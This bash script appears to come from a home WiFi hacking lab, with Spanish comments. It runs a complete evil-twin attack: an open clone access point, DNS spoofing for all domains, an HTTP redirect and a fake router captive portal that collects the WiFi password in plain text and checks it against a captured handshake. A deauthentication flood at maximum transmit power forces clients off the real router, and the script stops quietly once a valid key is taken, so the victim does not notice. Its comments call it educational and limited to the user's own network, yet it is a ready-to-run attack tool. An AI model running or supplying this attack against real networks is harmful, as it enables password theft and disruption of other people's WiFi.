#!/usr/bin/env bash
# =============================================================================
#  04-evil-twin-portal.sh  —  EVIL TWIN "de clase": clon ABIERTO + portal cautivo
# =============================================================================
#  >>> OBJETIVO DIDACTICO <<<
#  Obtener la clave WiFi EN TEXTO PLANO mediante INGENIERIA SOCIAL. Esto es lo
#  que NO se puede lograr atacando WPA2 directamente (WPA2 nunca envia la clave
#  por el aire; un clon WPA2 solo te da un handshake que hay que crackear).
#
#  COMO FUNCIONA, paso a paso:
#    1. La Intel (IF_AP) levanta un AP ABIERTO con el MISMO nombre de tu red.
#    2. dnsmasq reparte IP (DHCP) y manda TODOS los dominios al portal (DNS spoof).
#    3. La TP-Link (IF_ATACA) echa a TU móvil del router real (deauth DIRIGIDO,
#       solo a la MAC del móvil) -> el móvil cliente se queda sin internet.
#    4. Tocas la red clonada (el SSID objetivo) en el movil -> entra al clon ABIERTO.
#    5. iOS ve "red sin internet" y ABRE SOLO el portal cautivo (CNA).
#    6. El portal (pagina falsa estilo "router") pide la clave WiFi. La victima
#       la escribe EN LA WEB (texto plano) -> la capturamos directo.
#    7. El portal VALIDA esa clave contra tu handshake/PMKID real:
#         correcta   -> "listo", la guardamos en claro
#         incorrecta -> "clave erronea, reintente" (como un router de verdad)
#
#  POR QUE EL PORTAL Y NO UN "CLON WPA2":
#    WPA2 NUNCA transmite la contrasena. Un clon WPA2 solo capturaria un
#    handshake (M2) = hay que crackearlo offline, NO te revela la clave.
#    El texto plano SOLO se obtiene enganando a la persona para que la escriba
#    en una web. Ese es el reto real del ataque (y por eso a los usuarios se
#    les ensena a NUNCA escribir su clave WiFi en una pagina).
#
#  DIFERENCIA CON 02-evil-twin.sh: este script es la version dedicada y limpia
#  de la variante "portal" (plaintext), con log predecible en $LOG y pensado
#  para lanzarse DESACOPLADO (systemd-run) para que no se caiga si se corta el
#  SSH de control.
#
#  !!  SOLO contra TU red y TU móvil. Controla el equipo antena por CABLE de red.  !!
#  Uso:   sudo bash 04-evil-twin-portal.sh
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"

LOG="/tmp/evil-portal.log"            # log unico y predecible para monitorear
: > "$LOG"
log(){ echo "$*" | tee -a "$LOG" >&2; }

# -- 0. Validacion: necesitamos un handshake/PMKID real para comprobar claves --
if ls "$CAP_DIR"/*.hc22000 >/dev/null 2>&1; then
  ok "Validacion lista: el portal comparara las claves con tu handshake/PMKID real."
else
  warn "No hay captura (.hc22000). El portal GUARDARA las claves pero NO podra"
  warn "decir si son correctas. Corre antes:  sudo bash $DIR/03-handshake.sh"
fi

PIDS=(); TMP=$(mktemp -d); EXITO_FILE="$TMP/exito"
limpiar(){ echo; warn "Limpiando y devolviendo la red a la normalidad..."
  for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done
  pkill -f "hostapd $TMP"      2>/dev/null
  pkill -f "dnsmasq.*$TMP"     2>/dev/null
  pkill -f "wifi-lab/portal/server.py" 2>/dev/null
  pkill -f "aireplay-ng --deauth"      2>/dev/null
  iptables -t nat -F 2>/dev/null
  # Quitar la apertura temporal del firewall -> vuelve a quedar endurecido.
  portal_fw_off
  ip addr flush dev "$IF_AP" 2>/dev/null
  nmcli dev set "$IF_AP" managed yes 2>/dev/null
  monitor_off "$IF_ATACA"
  rm -rf "$TMP"
  ok "Listo. La Intel vuelve a ser WiFi normal y el firewall endurecido."; exit 0; }
trap limpiar INT TERM HUP

# -- 0.5 FIREWALL: tu ufw tiene politica DROP (solo SSH por Tailscale). Hay que
#    permitir DHCP/DNS/HTTP de los clientes del twin en la interfaz del AP, o el
#    móvil cliente se asocia pero NUNCA recibe IP ni llega al portal. Se revierte al salir.
info "Abriendo el firewall en la interfaz del AP ($IF_AP) temporalmente…"
portal_fw_on && ok "Firewall abierto en $IF_AP (DHCP/DNS/HTTP). Se cierra al salir."

# -- 1. AP FALSO abierto (hostapd) --------------------------------------------
info "Levantando AP falso ABIERTO '$SSID' en la Intel ($IF_AP), canal $CANAL..."
# Liberar la tarjeta de NetworkManager ANTES de hostapd (evita la carrera
# que hace fallar el AP si la Intel seguia asociada a otra red).
nmcli dev disconnect "$IF_AP" 2>/dev/null
nmcli dev set "$IF_AP" managed no 2>/dev/null
rfkill unblock wlan 2>/dev/null
sleep 1
cat > "$TMP/hostapd.conf" <<H
interface=$IF_AP
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CANAL
auth_algs=1
wmm_enabled=0
# ignore_broadcast_ssid=0  -> el nombre SE anuncia (la victima lo ve en la lista)
H
# iwlwifi a veces falla el 1er init tras cambiar de modo: reintentamos bajando y
# subiendo la tarjeta entre intentos. Suele entrar al 2º.
HAPD_OK=0
for intento in 1 2 3; do
  ip link set "$IF_AP" down 2>/dev/null; sleep 1
  ip link set "$IF_AP" up   2>/dev/null; sleep 1
  : > "$TMP/hostapd.log"
  hostapd "$TMP/hostapd.conf" >"$TMP/hostapd.log" 2>&1 & HPID=$!
  sleep 4
  if grep -q "AP-ENABLED" "$TMP/hostapd.log"; then HAPD_OK=1; PIDS+=($HPID); break; fi
  warn "hostapd intento $intento fallo, reintentando…"; kill "$HPID" 2>/dev/null; sleep 2
done
if [ "$HAPD_OK" = 1 ]; then
  ip addr flush dev "$IF_AP"; ip addr add "$PORTAL_IP/24" dev "$IF_AP"
  ok "AP falso levantado y anunciando '$SSID'."
else
  err "hostapd no pudo iniciar tras 3 intentos:"; tail -6 "$TMP/hostapd.log"; limpiar
fi

# -- 2. DHCP + DNS que apunta TODO al portal ----------------------------------
info "Arrancando DHCP/DNS (dnsmasq)..."
cat > "$TMP/dnsmasq.conf" <<D
interface=$IF_AP
bind-interfaces
dhcp-range=$PORTAL_RANGO
dhcp-option=3,$PORTAL_IP
dhcp-option=6,$PORTAL_IP
address=/#/$PORTAL_IP
D
dnsmasq -C "$TMP/dnsmasq.conf" -d >"$TMP/dnsmasq.log" 2>&1 & PIDS+=($!)

# Redirige cualquier HTTP (por IP o dominio) hacia el portal
iptables -t nat -F
iptables -t nat -A PREROUTING -i "$IF_AP" -p tcp --dport 80 -j DNAT --to "$PORTAL_IP:80"

# -- 3. Portal cautivo (pagina falsa de router) -------------------------------
info "Levantando portal cautivo en http://$PORTAL_IP ..."
BSSID="$BSSID" SSID="$SSID" CAP_DIR="$CAP_DIR" EVIL_EXITO="$EXITO_FILE" python3 "$DIR/portal/server.py" >>"$LOG" 2>&1 & PIDS+=($!)
sleep 1

# -- 4. Deauth DIRIGIDO al móvil (lo saca del router real) -------------------
info "Subiendo potencia de $IF_ATACA y lanzando FLOOD de deauth al router real..."
monitor_on "$IF_ATACA" "$CANAL"
# Potencia de la antena de ataque al maximo permitido (mejor alcance del flood).
iw dev "$IF_ATACA" set txpower fixed 2000 2>/dev/null || true
iw dev "$IF_ATACA" info 2>/dev/null | grep -i txpower | sed "s/^/   [tx] /"
# FLOOD de deauth: varios aireplay EN PARALELO, TODOS restringidos a TU BSSID.
#   -a "$BSSID" -c "$CLIENTE"  -> dirigido a tu móvil (lo saca una y otra vez)
#   -a "$BSSID"                -> broadcast a esa red (tumba a sus clientes)
# Siempre con -a "$BSSID": NO toca ninguna red vecina. Esto hace que el router
# real sea casi inusable aunque siga encendido (no se puede "apagar" el beacon,
# pero si ahogar la red). Combinalo con acercar el móvil cliente al equipo antena y alejar el router.
for i in 1 2 3; do
  # dirigido al cliente (solo si conocemos su MAC)
  [ -n "$CLIENTE" ] && { aireplay-ng --deauth 0 -a "$BSSID" -c "$CLIENTE" "$IF_ATACA" >>"$TMP/deauth.log" 2>&1 & PIDS+=($!); }
  # broadcast a toda la red objetivo (siempre; es lo que sirve si no hay cliente)
  aireplay-ng --deauth 0 -a "$BSSID"               "$IF_ATACA" >>"$TMP/deauth.log" 2>&1 & PIDS+=($!)
done
ok "Flood activo (6 inyectores) restringido a $BSSID."

ok  "TODO EN MARCHA."
log "============================================================"
log " En el móvil cliente: Ajustes > WiFi > toca '$SSID' (la abierta)."
log " Saldra solo el portal. Escribe la clave: te dira si es correcta."
log " Monitor:  tail -f $LOG     |   claves:  $DIR/portal/capturadas.log"
log "============================================================"
touch "$DIR/portal/capturadas.log"
tail -f "$DIR/portal/capturadas.log" | tee -a "$LOG" & TAILPID=$!

# -- 5. CIERRE AUTOMATICO: espera a capturar una clave CORRECTA (el portal crea
#       EXITO_FILE) y entonces apaga el ataque limpiamente. Al desaparecer el
#       twin y parar el deauth, la victima se reconecta SOLA a su red real, como
#       si hubiera sido una reconexion normal y exitosa. (Ctrl+C corta igual.)
while [ ! -f "$EXITO_FILE" ]; do sleep 1; done
echo; ok "================= CLAVE CORRECTA CAPTURADA ================="
ok "Cerrando el ataque. La victima se reconectara sola a su red real…"
ok "Mira la clave en: $DIR/portal/capturadas.log"
kill "$TAILPID" 2>/dev/null
sleep 3   # deja que el móvil cliente reciba 'Conexion restablecida' antes de bajar todo
limpiar
